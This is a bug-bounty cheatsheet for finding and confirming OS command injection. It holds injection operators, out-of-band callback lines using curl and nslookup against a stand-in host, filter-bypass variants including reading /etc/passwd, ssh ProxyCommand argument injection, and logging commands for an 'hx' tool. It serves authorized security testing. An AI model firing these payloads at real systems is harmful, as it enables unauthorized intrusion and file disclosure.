<!-- Original hiroX cheatsheet. Sources: PayloadsAllTheThings (MIT), Claude-BugHunter (CC BY 4.0). Payload strings preserved; prose original. -->
# Command injection payload cheatsheet

## When to use

Use this when a parameter plausibly reaches a shell: diagnostics and ping fields,
host and URL importers, document converters, backup and export jobs, webhook
testers, and admin configuration fields. The class pays critical, so confirm the
smallest execution proof first and keep every test non-destructive.

## Contexts and signals

| Context | What to try | What proves it |
|---|---|---|
| Form body feeding `system()` | `;id`, `\|id`, `&&id` at the end | OS output, or delay from `;sleep 7` |
| JSON API field | Same operators inside a JSON string | Computed canary or OOB hit |
| Filename or export name | `;sleep 7` inside the filename | Timing delta against control |
| Appended-argument-only sink | `--use-askpass=`, curl `-o` redirect | File written or callback fired |
| Blind backend processor | `;curl http://<token>.oob.example/` | DNS or HTTP hit from target IP |
| Config-as-code field | Template or config primitives | Rendered value or callback |

## Canary

Embed a marker that cannot appear by reflection. Send `;printf bf71337$((6*7))`
so the response can contain `bf7133742` only if the shell evaluated it. Use the
same marker in OOB paths such as `bf71337.oob.example/x`; a literal token copied
into the request proves nothing, a computed one does.

## Minimal payloads

```sh
;printf bf71337$((6*7))
|printf bf71337$((6*7))
&&printf bf71337$((6*7))
$(printf bf71337)
`printf bf71337`
%0aprintf bf71337
```

```bat
& echo bf71337
| echo bf71337
&& echo bf71337
```

Blind proof, one callback: `;curl http://bf71337.oob.example/x` or
`;nslookup bf71337.oob.example`. Keep `sleep` at 5 to 7 seconds, one request.

## Encoding and bypasses

| Blocked | Variant |
|---|---|
| spaces | `${IFS}`, `{cat,/etc/passwd}`, `$'\x20'` |
| slash | `${HOME:0:1}`, `$(printf '\x2f')` |
| quotes | `w'h'o'am'i`, `w"h"o"am"i` |
| command keywords | `$@`, `$()`, `/???/??t /???/p??s??` |
| newline or semicolon | `%0a`, `%09`, backslash newline |
| URL filtering | double encode `%253b`, mixed case |
| Windows escaping | `^`, `%COMSPEC%`, `%PROGRAMFILES:~10,-5%` |
| args only, no shell | `--use-askpass`, ssh `-oProxyCommand` |

## Confirmation

Prove execution, not reflection: the response or callback must contain the
computed marker, real command output such as `uid=`, or a timing delta of five
seconds or more. Include the control: the same request with the operator
removed, and a second timing request using `sleep 0`. For blind cases, poll the
collector and correlate source IP, timestamp, and the unique path.

## False positives and traps

1. The canary is reflected because you typed it. Use a computed marker.
2. The content type is wrong for the endpoint, so the value never reaches the
   sink and the normal 200 looks safe. Match form or JSON encoding.
3. A slow WAF or queue delay reads as blind injection. Repeat three times and
   compare against a control.
4. The value sits inside quotes or an escaped argument, so `;` is literal. Test
   argument injection separately.
5. Async jobs execute after the response. Absence now is not absence later.
6. `sleep` and DNS payloads add load. Keep them minimal and in program rules.

## Write-back

```bash
hx coverage set --class command-injection --shape '<shape>' --identity <identity> \
  --verdict tested|blocked|not_applicable|partial --evidence '<path>' --note '<what died>'
```

A new endpoint goes to `hx op add --method <M> --url '<URL>' --auth <identity>`.
Medium or above: `hx finding add ...` then `hx report new --finding <F-ID>`.
